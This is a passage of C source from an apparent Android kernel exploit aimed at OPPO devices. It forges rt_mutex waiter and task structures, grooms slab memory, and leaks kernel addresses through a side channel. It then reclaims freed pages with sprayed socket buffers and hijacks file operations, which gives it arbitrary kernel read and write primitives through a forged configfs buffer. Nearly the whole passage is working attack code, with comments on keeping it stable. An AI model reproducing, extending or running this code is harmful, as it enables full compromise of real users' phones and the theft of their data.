      char *sb = getenv("GHOSTLOCK_SLIDE_BOOTID");
      if (sb && (sb[0] == 's' || sb[0] == 'S')) {
        write_left = SLIDE_RANDOM_BOOT_ID_DATA;
      } else if (sb && (sb[0] == 'd' || sb[0] == 'D')) {
        write_left = SLIDE_BOOTID_DATA;
      }
      pr_info("slide topo: parent=%s p0=%016llx left=%s p0=%016llx\n",
              (write_pc == SLIDE_NFULNL_LOGGER) ? "nfulnl" : "loggers",
              (unsigned long long)write_pc,
              (write_left == SLIDE_BOOTID_DATA) ? "bootid_data" : "sysctl_bootid",
              (unsigned long long)write_left);
    }
    slide_topo_parent = write_pc;
    slide_topo_left = write_left;
    write_right = 0;
    /* fake_task not init_task — avoids init_task PI wake panic on OPPO. */
    waiter_task = fake_task;
    task_group = SLIDE_ROOT_TASK_GROUP;
    pi_top_task = fake_task;
  } else if (pselect_custom_write == 1) {
    /*
     * Left-write: *left = parent|color (full 8 bytes).
     * store_value=0 → parent=page_base (proven). Non-zero custom_value only
     * when caller explicitly sets it (fake_fops for the FOPS hijack).
     */
    write_pc = pselect_custom_value ? pselect_custom_value : base;
    write_right = 0;
    write_left = pselect_custom_target;
    waiter_task = fake_task;
    task_group = SLIDE_ROOT_TASK_GROUP;
    pi_top_task = fake_task;
  } else if (!pselect_custom_write) {
    /* fake_task only — never init_task on OPPO (wake path panic). */
    waiter_task = fake_task;
    task_group = SLIDE_ROOT_TASK_GROUP;
    pi_top_task = fake_task;
    /*
     * DEPRECATED on PKJ110: page parent-store write_pc=misc.fops-8 panics
     * (walks real ashmem_fops as rb). ASO uses stack mode=1 left-write
     * after prepare; page must stay leaf-safe (zeros). Do NOT arm misc-8.
     */
    write_pc = 0;
    write_right = 0;
    write_left = 0;
  }

  for (size_t chunk = 0; chunk < SKB_SEND_SIZE; chunk += ORDER3_SIZE) {
    unsigned char *p = skb_buf + chunk + SKB_FRAG_BIAS;

    put32(p, LOCK_OFF + 0x00, 0);
    if (payload_mode == PAGE_PAYLOAD_SLIDE || pselect_custom_write == 1) {
      /* SLIDE / stack left-write: empty lock waiters (device-proven alive). */
      put64(p, LOCK_OFF + 0x08, 0);
      put64(p, LOCK_OFF + 0x10, 0);
      put64(p, LOCK_OFF + 0x18, 0);
    } else if (payload_mode == PAGE_PAYLOAD_FOPS) {
      /*
       * FOPS page for ASO: same empty lock as SLIDE. Do NOT set owner
       * HAS_WAITERS with page parent-store (misc.fops-8 path panics).
       * Stack mode=1 supplies the left-write after prepare.
       */
      put64(p, LOCK_OFF + 0x08, 0);
      put64(p, LOCK_OFF + 0x10, 0);
      put64(p, LOCK_OFF + 0x18, 0);
    } else {
      put64(p, LOCK_OFF + 0x08, 0);
      put64(p, LOCK_OFF + 0x10, 0);
      put64(p, LOCK_OFF + 0x18, fake_task | 1ULL);
    }

    /*
     * W0 layout:
     * - SLIDE / custom left-write: tree carries write_* .
     * - FOPS / mode2: tree zeros; pi_tree carries parent-store.
     */
    if (payload_mode == PAGE_PAYLOAD_FOPS && pselect_custom_write != 1) {
      put64(p, W0_OFF + 0x00, 0);
      put64(p, W0_OFF + 0x08, 0);
      put64(p, W0_OFF + 0x10, 0);
    } else {
      put64(p, W0_OFF + 0x00, write_pc);
      put64(p, W0_OFF + 0x08, write_right);
      put64(p, W0_OFF + 0x10, write_left);
    }
    put32(p, W0_OFF + FAKE_WAITER_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
    put64(p, W0_OFF + FAKE_WAITER_TREE_DEADLINE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x00, write_pc);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x08, write_right);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_ENTRY_OFF + 0x10, write_left);
    put32(p, W0_OFF + FAKE_WAITER_PI_TREE_PRIO_OFF, FAKE_WAITER_PRIO);
    put64(p, W0_OFF + FAKE_WAITER_PI_TREE_DEADLINE_OFF, 0);
    put64(p, W0_OFF + FAKE_WAITER_TASK_OFF,
          (payload_mode == PAGE_PAYLOAD_FOPS)
              ? (uint64_t)fake_task
              : waiter_task);
    put64(p, W0_OFF + FAKE_WAITER_LOCK_OFF, fake_lock);
    put32(p, W0_OFF + FAKE_WAITER_WAKE_STATE_OFF, 3);
    put64(p, W0_OFF + FAKE_WAITER_WW_CTX_OFF, 0);

    put32(p, FAKE_TASK_OFF + FAKE_TASK_USAGE_OFF, 0x100);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_NORMAL_PRIO_OFF, FAKE_TASK_PRIO);
    put32(p, FAKE_TASK_OFF + FAKE_TASK_PI_LOCK_OFF, 0);
    if (payload_mode == PAGE_PAYLOAD_SLIDE) {
      /* slide: classic lock-tree style; pi_waiters still point at W0 */
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
    } else {
      /*
       * FOPS / custom: JoinChang — fake_task.pi_waiters → W0.pi_tree so
       * dequeue_pi parent-stores write_pc into *target.
       */
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
      put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_WAITERS_OFF + 0x08,
            fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF);
    }
    put64(p, FAKE_TASK_OFF + FAKE_TASK_TASK_GROUP_OFF, task_group);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_TOP_TASK_OFF, pi_top_task);
    put64(p, FAKE_TASK_OFF + FAKE_TASK_PI_BLOCKED_ON_OFF, 0);

    put64(p, RIGHT_OFF + 0x00, fake_parent);
    put64(p, RIGHT_OFF + 0x08, 0);
    put64(p, RIGHT_OFF + 0x10, 0);

    put64(p, LEFT_OFF + 0x00, fake_parent);
    put64(p, LEFT_OFF + 0x08, 0);
    put64(p, LEFT_OFF + 0x10, 0);

    if (payload_mode == PAGE_PAYLOAD_FOPS) {
      put_fake_fops_table(p, FOPS_TABLE_OFF);
    }
  }
  return 1;
}

uintptr_t prepare_kernel_page(int payload_mode) {
  /* AUDIT R42: unified state reset at entry so fail: cleanup is exact. */
  close_reclaim_sockets();
  prepare_page_state_cleanup(); /* AUDIT R42: clear any prior leftovers */
  memfd_leak = -1;
  child_leak = -1;
  reclaim_skb_sent_count = 0;
  int pcp_shaping_sv[2] = {-1, -1};
  mm_objs_per_slab = ORDER3_SIZE / MM_STRUCT_SZ;

  if (prepare_ctxs() != 0) {
    goto fail;
  }

  skb_buf = malloc(SKB_SEND_SIZE);
  if (!skb_buf) {
    pr_warning("prepare_kernel_page: skb_buf malloc OOM size=%zu — "
               "reporting failure\n", (size_t)SKB_SEND_SIZE);
    fsync(STDERR_FILENO);
    goto fail;
  }
  memset(skb_buf, 0x41, SKB_SEND_SIZE);

  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    prepare_ctx.childs[i] = clone_child();
    if (prepare_ctx.childs[i] <= 0) {
      pr_warning("prepare_kernel_page: prepare clone %zu/%zu failed errno=%d "
                 "— aborting groom\n", i, prepare_ctx.mm_cnt, errno);
      fsync(STDERR_FILENO);
      goto fail;
    }
    prepare_ctx.memfds[i] = open_memfd(prepare_ctx.childs[i]);
    if (prepare_ctx.memfds[i] < 0) { /* AUDIT R42: fail and clean up all */
      pr_warning("prepare_kernel_page: prepare open_memfd[%zu] failed errno=%d\n",
                 i, errno);
      goto fail;
    }
  }

  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    spray_ctx.childs[i] = clone_child();
    if (spray_ctx.childs[i] <= 0) {
      pr_warning("prepare_kernel_page: spray clone %zu/%zu failed errno=%d — "
                 "aborting groom\n", i, spray_ctx.mm_cnt, errno);
      fsync(STDERR_FILENO);
      goto fail;
    }
    spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
    if (spray_ctx.memfds[i] < 0) { /* AUDIT R42 */
      pr_warning("prepare_kernel_page: spray open_memfd[%zu] failed errno=%d\n",
                 i, errno);
      goto fail;
    }
  }

  int cpu_count = (int)sysconf(_SC_NPROCESSORS_ONLN);
  ks = kernelsnitch_setup(
      MM_STRUCT_SZ, MM_ORDER, cpu_count, KSNITCH_COLLISIONS, 0, 0);
  if (!ks) { /* AUDIT R42 */
    pr_warning("prepare_kernel_page: kernelsnitch_setup failed\n");
    goto fail;
  }

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.childs[i] = clone_child();
    if (pre_ctx.childs[i] <= 0) {
      pr_warning("prepare_kernel_page: pre clone %zu/%zu failed errno=%d — "
                 "aborting groom\n", i, pre_ctx.mm_cnt, errno);
      fsync(STDERR_FILENO);
      goto fail;
    }
  }
  child_leak = clone_leak_child();
  if (child_leak <= 0) { /* AUDIT R42: clone failure must abort groom */
    pr_warning("prepare_kernel_page: clone_leak_child failed errno=%d\n", errno);
    goto fail;
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.childs[i] = clone_child();
    if (post_ctx.childs[i] <= 0) {
      pr_warning("prepare_kernel_page: post clone %zu/%zu failed errno=%d — "
                 "aborting groom\n", i, post_ctx.mm_cnt, errno);
      fsync(STDERR_FILENO);
      goto fail;
    }
  }

  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
    if (pre_ctx.memfds[i] < 0) goto fail; /* AUDIT R42 */
  }
  memfd_leak = open_memfd(child_leak);
  if (memfd_leak < 0) { /* AUDIT R42: memfd_leak < 0 is fatal to the groom */
    pr_warning("prepare_kernel_page: open_memfd(child_leak) failed errno=%d\n",
               errno);
    goto fail;
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
    if (post_ctx.memfds[i] < 0) goto fail; /* AUDIT R42 */
  }

  /* AUDIT R42: clear childs[i] to -1 immediately after every kill_child so a
   * later cleanup pass can never re-kill a reused pid. */
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    kill_child(pre_ctx.childs[i]);
    pre_ctx.childs[i] = -1;
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    kill_child(post_ctx.childs[i]);
    post_ctx.childs[i] = -1;
  }
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) {
    kill_child(spray_ctx.childs[i]);
    spray_ctx.childs[i] = -1;
  }
  /* Fuel slabs must also be dead before we close their memfds as drain fuel:
   * proc_mem_open() uses mmgrab() (mm_count), so closing /proc/pid/mem only
   * drops the last reference once the child itself has exited and been reaped
   * (verified on device: closing memfds of living children frees 0 mms). */
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    kill_child(prepare_ctx.childs[i]);
    prepare_ctx.childs[i] = -1;
  }
  while (waitpid(child_leak, NULL, 0) < 0) {
    if (errno == EINTR) {
      continue;
    }
    break; /* ECHILD: already reaped, nothing to wait for */
  }
  child_leak = -1; /* AUDIT R42: reaped */

  if (!kernelsnitch_found_collisions(ks)) {
    pr_warning("KernelSnitch collision finding failed\n");
    goto fail; /* AUDIT R42 */
  }

  kernelsnitch_bruteforce(ks);
  uintptr_t leaked = ks->mm_struct;
  if (leaked == (uintptr_t)-1) {
    pr_warning("KernelSnitch mm_struct leak failed\n");
    goto fail; /* AUDIT R42 */
  }

  uintptr_t base = leaked & ~(ORDER3_SIZE - 1);
  if (!prepare_skb_payload(base, payload_mode)) {
    goto fail; /* AUDIT R42 */
  }

  /* AUDIT R42: SOCK_CLOEXEC on socketpairs. */
  if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, reclaim_sv) != 0) {
    pr_warning("prepare_kernel_page: reclaim socketpair failed errno=%d\n",
               errno);
    fsync(STDERR_FILENO);
    goto fail;
  }
  /*
   * AUDIT M1 (2026-12-05): this socketpair PINS the fake fops/task page (the
   * queued skb lives on its receive queue). The pselect route calls
   * dup2(read_fd, fd) over every fd bit set by the waiter words, and those
   * words are kernel pointers whose bits spill across the whole 0..319 range.
   * If reclaim_sv landed in that range it would be closed and the page freed
   * underneath the PI walk → panic.
   *
   * Move both ends above PSELECT_ROUTE_NFDS so they can never be clobbered.
   * (Their exact numbers depend on how many memfds are open at this point,
   * so relying on "it happens to land high" is not a guarantee.)
   */
  {
    /* AUDIT R42: F_DUPFD_CLOEXEC (>=400); on relocation failure close ALL
     * reclaim sockets and goto fail — never leave low fds 0..319 that the
     * pselect route's dup2() loop would clobber. */
    int hi0 = fcntl(reclaim_sv[0], F_DUPFD_CLOEXEC, 400);
    int hi1 = fcntl(reclaim_sv[1], F_DUPFD_CLOEXEC, 400);
    if (hi0 >= 400 && hi1 >= 400) {
      close(reclaim_sv[0]);
      close(reclaim_sv[1]);
      reclaim_sv[0] = hi0;
      reclaim_sv[1] = hi1;
    } else {
      if (hi0 >= 0) {
        close(hi0);
      }
      if (hi1 >= 0) {
        close(hi1);
      }
      pr_warning("prepare_kernel_page: could not relocate reclaim_sv "
                 "(%d,%d) above 400 — aborting\n", reclaim_sv[0], reclaim_sv[1]);
      close_reclaim_sockets();
      goto fail;
    }
  }
  /* cross-cache skb spray must hold enough 64KB skbs to absorb a burst of
   * discarded order-3 slabs from PCP. AF_UNIX send buffer autotunes by
   * SKB_TRUESIZE; 4 MiB is well under wmem_max (8 MiB on PKJ110). */
  int sndbuf = 4 << 20;
  setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  int sndbuf_actual = sndbuf;
  socklen_t sndbuf_len = sizeof(sndbuf_actual);
  /* AUDIT R42: record the kernel's actual SO_SNDBUF value. */
  if (getsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf_actual,
                 &sndbuf_len) != 0) {
    sndbuf_actual = sndbuf;
  }
  int reclaim_flags = fcntl(reclaim_sv[0], F_GETFL, 0);
  if (reclaim_flags >= 0) {
    fcntl(reclaim_sv[0], F_SETFL, reclaim_flags | O_NONBLOCK);
  }
  /* AUDIT R42: SOCK_CLOEXEC; unified fail: cleanup. */
  if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, pcp_shaping_sv) != 0) {
    pcp_shaping_sv[0] = pcp_shaping_sv[1] = -1;
    pr_warning("prepare_kernel_page: pcp shaping socketpair failed errno=%d\n",
               errno);
    fsync(STDERR_FILENO);
    goto fail;
  }

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = skb_buf;
  iov.iov_len = SKB_SEND_SIZE;

  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  /* AUDIT R42: pcp shaping sendmsg failure -> unified cleanup. */
  if (sendmsg(pcp_shaping_sv[0], &msg, 0) != (ssize_t)SKB_SEND_SIZE) {
    pr_warning("prepare_kernel_page: pcp shaping sendmsg failed errno=%d\n",
               errno);
    fsync(STDERR_FILENO);
    goto fail;
  }

  pin_to_core_soft(CORE);
  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  /*
   * AUDIT P-7/P-8 (round 4, 2026-12-12): this whole sequence was SYSCHK(close())
   * — every one an exit(-1). The closes ARE load-bearing (they free the pages
   * the skb will reclaim), so failures are reported, but they must not kill the
   * process: prepare_kernel_page() is reachable from fops.c:311's retry inside
   * the fake-fops window, and the remaining closes must still run.
   */
  int close_fail = 0;
  size_t per_slab = (size_t)mm_objs_per_slab; /* 25 for order-3 mm_struct */

  /*
   * Cross-cache mm_struct -> skb reclaim (round 41, verified with zero-fork
   * slabinfo accounting on PKJ110 15/15 runs):
   *
   * Kernel facts (mm/slub.c, kernel/fork.c, fs/proc/base.c):
   *   - proc_mem_open() holds mm_count via mmgrab() (not mm_users). All target
   *     and fuel children are killed and reaped BEFORE these closes so each
   *     close(memfd) drops the last mm_count reference and kmem_cache_frees
   *     the mm_struct slot.
   *   - A slab that becomes empty while frozen on cpu_slab->partial is NOT
   *     discarded immediately; it is discarded during a SUBSEQUENT
   *     put_cpu_partial() -> __unfreeze_partials() batch (when
   *     n->nr_partial >= s->min_partial == 5) or in __slab_free slab_empty
   *     when already unfrozen on node partial.
   *   - Therefore closing the last target fd right before sendmsg (with no
   *     later frees to trigger __unfreeze_partials) leaves the target slab
   *     frozen on cpu_slab->partial! Instead:
   *     (a) Prime node partial so n->nr_partial stays well above 5.
   *     (b) Close ALL target-page memfds (all pre_ctx, all post_ctx and
   *         memfd_leak) so the target slab goes empty right now.
   *     (c) Immediately run a dead-fuel close burst AFTER the target is
   *         empty to trigger __unfreeze_partials and discard_slab() a batch
   *         of empty order-3 slabs (including target) onto CPU 0 PCP
   *         (UNMOVABLE, order 3) lists.
   *     (d) Immediately send 64 x 64KB skbs on CORE. Each 64KB sendmsg gets
   *         one order-3 skb frag-0 page (data_len=0x8000 at page offset 0,
   *         filled from skb_buf[0xe80..]); ~64 frag-0 pages absorb the
   *         freshly released PCP batch. pcp_shaping_sv is closed AFTER the
   *         spray so its pages never get pushed above PCP head beforehand.
   */
  pin_to_core_soft(CORE);

  /* (a) Prime node partial: close 4 fds per slab on prepare_ctx slabs 0..11
   * and spray_ctx slabs 0..1 (14 non-empty slabs kept). */
  for (size_t pass = 0; pass < 4 && pass < per_slab; pass++) {
    for (size_t sl = 0; sl < 12; sl++) {
      size_t idx = sl * per_slab + pass;
      if (idx < prepare_ctx.mm_cnt && prepare_ctx.memfds[idx] >= 0) {
        if (close(prepare_ctx.memfds[idx]) != 0 && errno != EBADF) {
          close_fail++;
        }
        prepare_ctx.memfds[idx] = -1;
      }
    }
    for (size_t sl = 0; sl < 2; sl++) {
      size_t idx = sl * per_slab + pass;
      if (idx < spray_ctx.mm_cnt && spray_ctx.memfds[idx] >= 0) {
        if (close(spray_ctx.memfds[idx]) != 0 && errno != EBADF) {
          close_fail++;
        }
        spray_ctx.memfds[idx] = -1;
      }
    }
  }

  /* (b) Free ALL target-page slots including memfd_leak right now. */
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) {
    if (pre_ctx.memfds[i] >= 0) { /* AUDIT R42 */
      if (close(pre_ctx.memfds[i]) != 0 && errno != EBADF) {
        close_fail++;
      }
      pre_ctx.memfds[i] = -1;
    }
  }
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) {
    if (post_ctx.memfds[i] >= 0) { /* AUDIT R42 */
      if (close(post_ctx.memfds[i]) != 0 && errno != EBADF) {
        close_fail++;
      }
      post_ctx.memfds[i] = -1;
    }
  }
  if (memfd_leak >= 0) { /* AUDIT R42 */
    if (close(memfd_leak) != 0 && errno != EBADF) {
      close_fail++;
    }
    memfd_leak = -1;
  }

  /* (c) Drain burst AFTER target slab is empty: close prepare_ctx slabs
   * 12..15 (untouched full slabs) and then the remaining open fds of
   * prepare_ctx slabs 0..11 so ~16 empty slabs go through CPU partial
   * unfreeze/discard onto CPU 0 PCP. */
  for (size_t i = 12 * per_slab; i < 16 * per_slab && i < prepare_ctx.mm_cnt; i++) {
    if (prepare_ctx.memfds[i] >= 0) {
      if (close(prepare_ctx.memfds[i]) != 0 && errno != EBADF) {
        close_fail++;
      }
      prepare_ctx.memfds[i] = -1;
    }
  }
  for (size_t i = 0; i < 12 * per_slab && i < prepare_ctx.mm_cnt; i++) {
    if (prepare_ctx.memfds[i] >= 0) {
      if (close(prepare_ctx.memfds[i]) != 0 && errno != EBADF) {
        close_fail++;
      }
      prepare_ctx.memfds[i] = -1;
    }
  }

  /* (d) Immediate skb spray on CORE. */
  /* AUDIT R42: count only full-size SKB_SEND_SIZE sends. */
  reclaim_skb_sent_count = 0;
  for (int i = 0; i < 64; i++) {
    errno = 0;
    ssize_t sent = sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT);
    if (sent == (ssize_t)SKB_SEND_SIZE) {
      reclaim_skb_sent_count++;
    } else if (sent < 0) {
      break;
    }
  }
  pr_info("skb reclaim: sent=%d x %d bytes (sndbuf=%d)\n",
          reclaim_skb_sent_count, (int)SKB_SEND_SIZE, sndbuf_actual);

  /* Keep verified order: 64 skb sends first, then close pcp_shaping_sv. */
  if (pcp_shaping_sv[0] >= 0) {
    close(pcp_shaping_sv[0]);
  }
  if (pcp_shaping_sv[1] >= 0) {
    close(pcp_shaping_sv[1]);
  }
  pcp_shaping_sv[0] = pcp_shaping_sv[1] = -1;
  if (reclaim_skb_sent_count < 64) {
    /* AUDIT R42: never return a base without all 64 full skbs queued. */
    pr_warning("prepare_kernel_page: skb reclaim sent only %d/64 full skbs — "
               "aborting\n", reclaim_skb_sent_count);
    close_reclaim_sockets();
    goto fail;
  }
  if (close_fail) {
    pr_warning("prepare_kernel_page: %d memfd close(s) failed — continuing\n",
               close_fail);
  }

  /* AUDIT R42 success cleanup: free all remaining ctx resources, skb_buf and
   * ks BEFORE returning, but KEEP reclaim_sv open to pin the fake page.
   * prepare_ctx/spray_ctx/pre_ctx/post_ctx and skb_buf are static to util.c
   * (no external file references them); child pids were already killed. */
  struct mm_ctx *rem_ctxs[4] = {&prepare_ctx, &spray_ctx, &pre_ctx, &post_ctx};
  for (int c = 0; c < 4; c++) {
    struct mm_ctx *ctx = rem_ctxs[c];
    if (ctx->memfds) {
      for (size_t i = 0; i < ctx->mm_cnt; i++) {
        if (ctx->memfds[i] >= 0) {
          close(ctx->memfds[i]);
          ctx->memfds[i] = -1;
        }
      }
    }
  }
  free_ctx_storage(&prepare_ctx);
  free_ctx_storage(&spray_ctx);
  free_ctx_storage(&pre_ctx);
  free_ctx_storage(&post_ctx);
  free(skb_buf);
  skb_buf = NULL;
  if (ks != NULL) {
    kernelsnitch_cleanup(ks);
    ks = NULL;
  }

  return base;

fail:
  /* AUDIT R42: unified failure cleanup — no leaked pause children, memfds,
   * sockets, skb_buf or ks; caller sees 0 and can retry/restore fops. */
  reclaim_skb_sent_count = 0;
  close_reclaim_sockets();
  if (pcp_shaping_sv[0] >= 0) {
    close(pcp_shaping_sv[0]);
    pcp_shaping_sv[0] = -1;
  }
  if (pcp_shaping_sv[1] >= 0) {
    close(pcp_shaping_sv[1]);
    pcp_shaping_sv[1] = -1;
  }
  cleanup_page_prepare_state();
  return 0;
}

uintptr_t prepare_good_kernel_page(int payload_mode) {
  int max_attempts = KERNEL_PAGE_SETUP_ATTEMPTS;
  if (payload_mode == PAGE_PAYLOAD_SLIDE) {
    max_attempts = SLIDE_KERNEL_PAGE_SETUP_ATTEMPTS;
  } else if (payload_mode == PAGE_PAYLOAD_FOPS) {
    /*
     * Custom write (live FOPS path) usually hits the first spray; cap
     * retries to 3 to keep the kernel dirty window short. Classic
     * non-custom diagnostics keep the full FOPS_KERNEL_PAGE_SETUP_ATTEMPTS.
     */
    if (pselect_custom_write_enabled()) {
      max_attempts = 3;
    } else {
      max_attempts = FOPS_KERNEL_PAGE_SETUP_ATTEMPTS;
    }
  }
  for (int attempt = 1; attempt <= max_attempts; attempt++) {
    uintptr_t base = prepare_kernel_page(payload_mode);
    if (base) {
      return base;
    }
    pr_warning("prepare_kernel_page retry %d/%d\n", attempt,
               max_attempts);
  }
  pr_warning("prepare_kernel_page did not find usable nonzero source pointers\n");
  return 0;
}

/* configfs ioctl/pread can hang too (run82: kernel_read_data of the
 * pipebuf slot stuck forever during the self-patch stage). Same 2s
 * SIGALRM guard as pipe_timed_read — EINTR makes the op fail cleanly
 * instead of wedging the exploit. */
static void cfg_alarm_nop(int sig) {
  (void)sig;
}
/* AUDIT R42: serialize cfg_alarm_set..restore so concurrent/nested configfs
 * ops cannot steal or clobber each other's SIGALRM handler. */
static pthread_mutex_t g_cfg_alarm_mtx = PTHREAD_MUTEX_INITIALIZER;

static unsigned int cfg_alarm_set(struct sigaction *old) {
  /* AUDIT R42: disarm any pre-existing (watchdog/nested) alarm and remember
   * its remaining seconds so restore can put it back. */
  unsigned int remaining = alarm(0);
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = cfg_alarm_nop;
  sigemptyset(&sa.sa_mask);
  sa.sa_flags = 0; /* no SA_RESTART: syscalls get EINTR */
  sigaction(SIGALRM, &sa, old);
  alarm(2);
  return remaining;
}
static void cfg_alarm_restore(const struct sigaction *old,
                              unsigned int remaining) {
  alarm(0);
  sigaction(SIGALRM, old, NULL);
  if (remaining > 0) { /* AUDIT R42: restore caller/watchdog alarm */
    alarm(remaining);
  }
}

ssize_t configfs_write_once(int fd, uintptr_t target, const void *data, size_t len) {
  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  put64(blob, CFG_BIN_BUFFER_OFF - ASHMEM_NAME_PREFIX_LEN, target);
  put32(blob, CFG_BIN_BUFFER_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, len);
  put32(blob, CFG_CB_MAX_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  pthread_mutex_lock(&g_cfg_alarm_mtx); /* AUDIT R42 */
  struct sigaction sa_old;
  unsigned int cfg_rem = cfg_alarm_set(&sa_old);
  errno = 0;
  int set_ret = try_set_ashmem_name_blob(fd, blob, sizeof(blob));
  int set_errno = errno;
  if (set_ret != 0) {
    cfg_alarm_restore(&sa_old, cfg_rem);
    pthread_mutex_unlock(&g_cfg_alarm_mtx);
    errno = set_errno;
    return -1;
  }

  errno = 0;
  errno = 0;
  ssize_t wr = pwrite(fd, data, len, 0);
  int wr_errno = errno; /* preserve pwrite errno across alarm/sigaction */
  cfg_alarm_restore(&sa_old, cfg_rem);
  pthread_mutex_unlock(&g_cfg_alarm_mtx);
  errno = wr_errno;
  return wr;
}

ssize_t configfs_read_once(int fd, uintptr_t target, void *data, size_t len) {
  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  off_t pos = (off_t)(ASHMEM_PREFIX_COUNT - len);
  uintptr_t page = target - (uintptr_t)pos;
  put64(blob, CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN, page);
  put32(blob, CFG_NEEDS_READ_FILL_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  pthread_mutex_lock(&g_cfg_alarm_mtx); /* AUDIT R42 */
  struct sigaction sa_old;
  unsigned int cfg_rem = cfg_alarm_set(&sa_old);
  errno = 0;
  int set_ret = try_set_ashmem_name_blob(fd, blob, sizeof(blob));
  int set_errno = errno;
  pr_info("cfg rd: set_name ret=%d errno=%d page=%016zx pos=%016llx "
          "len=%zu\n",
          set_ret, set_errno, (size_t)page,
          (unsigned long long)pos, len);
  fsync(STDERR_FILENO);
  if (set_ret != 0) {
    cfg_alarm_restore(&sa_old, cfg_rem);
    pthread_mutex_unlock(&g_cfg_alarm_mtx);
    errno = set_errno;
    return -1;
  }

  errno = 0;
  errno = 0;
  ssize_t rd = pread(fd, data, len, pos);
  int rd_errno = errno; /* preserve pread errno (e.g. EINTR) across logging/restore */
  pr_info("cfg rd: pread ret=%zd errno=%d\n", rd, rd < 0 ? rd_errno : 0);
  cfg_alarm_restore(&sa_old, cfg_rem);
  pthread_mutex_unlock(&g_cfg_alarm_mtx);
  errno = rd_errno;
  return rd;
}

int is_kernel_ptr(uintptr_t value) {
  return value >= 0xffff800000000000ULL;
}

int is_direct_ptr(uintptr_t value) {
  return value >= DIRECT_MAP_BASE && value < DIRECT_MAP_END;
}

/*
 * AUDIT M (2026-12-05): is_direct_ptr() cannot distinguish a genuine physmap
 * HEAP page from the physmap alias of the kernel image itself
 * (p0_data_alias(...) produces 0xffffff80xxxxxxxx, which is inside
 * [DIRECT_MAP_BASE, DIRECT_MAP_END)). The project's iron rule is "image
 * (including its alias) → configfs; slab/heap → pipe", and a pipe read of an
 * image page panics. Callers that want "heap only" must exclude the alias
 * range explicitly, which is what this predicate is for.
 */
int is_image_alias_ptr(uintptr_t value) {
  uintptr_t lo = p0_data_alias(KIMAGE_TEXT_BASE);
  return value >= lo && value < lo + SG_KIMAGE_SPAN;
}

uint64_t kernel_read64(int fd, uintptr_t target) {
  uint64_t value = 0;
  ssize_t n = kernel_read_data(fd, target, &value, sizeof(value));
  if (n != (ssize_t)sizeof(value)) {
    return 0;
  }
  return value;
}

/*
 * AUDIT (2026-12-05): the configfs fake-fops primitive has NO intrinsic
 * length limit — the request length is encoded into the ppos and handed to
 * copy_to_iter/copy_from_iter. Exceeding the target's slab object size makes
 * HARDENED_USERCOPY abort (usercopy_abort → panic_on_oops), which is exactly
 * why secureguard.c caps its chunks at 2696 and pipe.c reads slabs 256 bytes
 * at a time. Enforce a documented ceiling here so a new caller cannot
 * silently reintroduce the panic, and reject len==0 / >u32 (the size field
 * is a u32 in the forged configfs_buffer and would truncate).
 */
#define CFG_MAX_XFER 2696

static int cfg_len_ok(size_t len) {
  if (len == 0) {
    pr_warning("configfs: refusing zero-length transfer\n");
    return 0;
  }
  if (len > CFG_MAX_XFER) {
    pr_warning("configfs: refusing %zu-byte transfer (max %d; larger copies "
               "cross slab objects and trip HARDENED_USERCOPY)\n",
               len, CFG_MAX_XFER);
    return 0;
  }
  if (len > 0xffffffffu) {
    pr_warning("configfs: refusing %zu-byte transfer (size field is u32)\n",
               len);
    return 0;
  }
  return 1;
}

ssize_t kernel_write_data(int fd, uintptr_t target, const void *data, size_t len) {
  if (!cfg_len_ok(len)) {
    errno = EINVAL;
    return -1;
  }
  return configfs_write_once(fd, target, data, len);
}

ssize_t kernel_read_data(int fd, uintptr_t target, void *data, size_t len) {
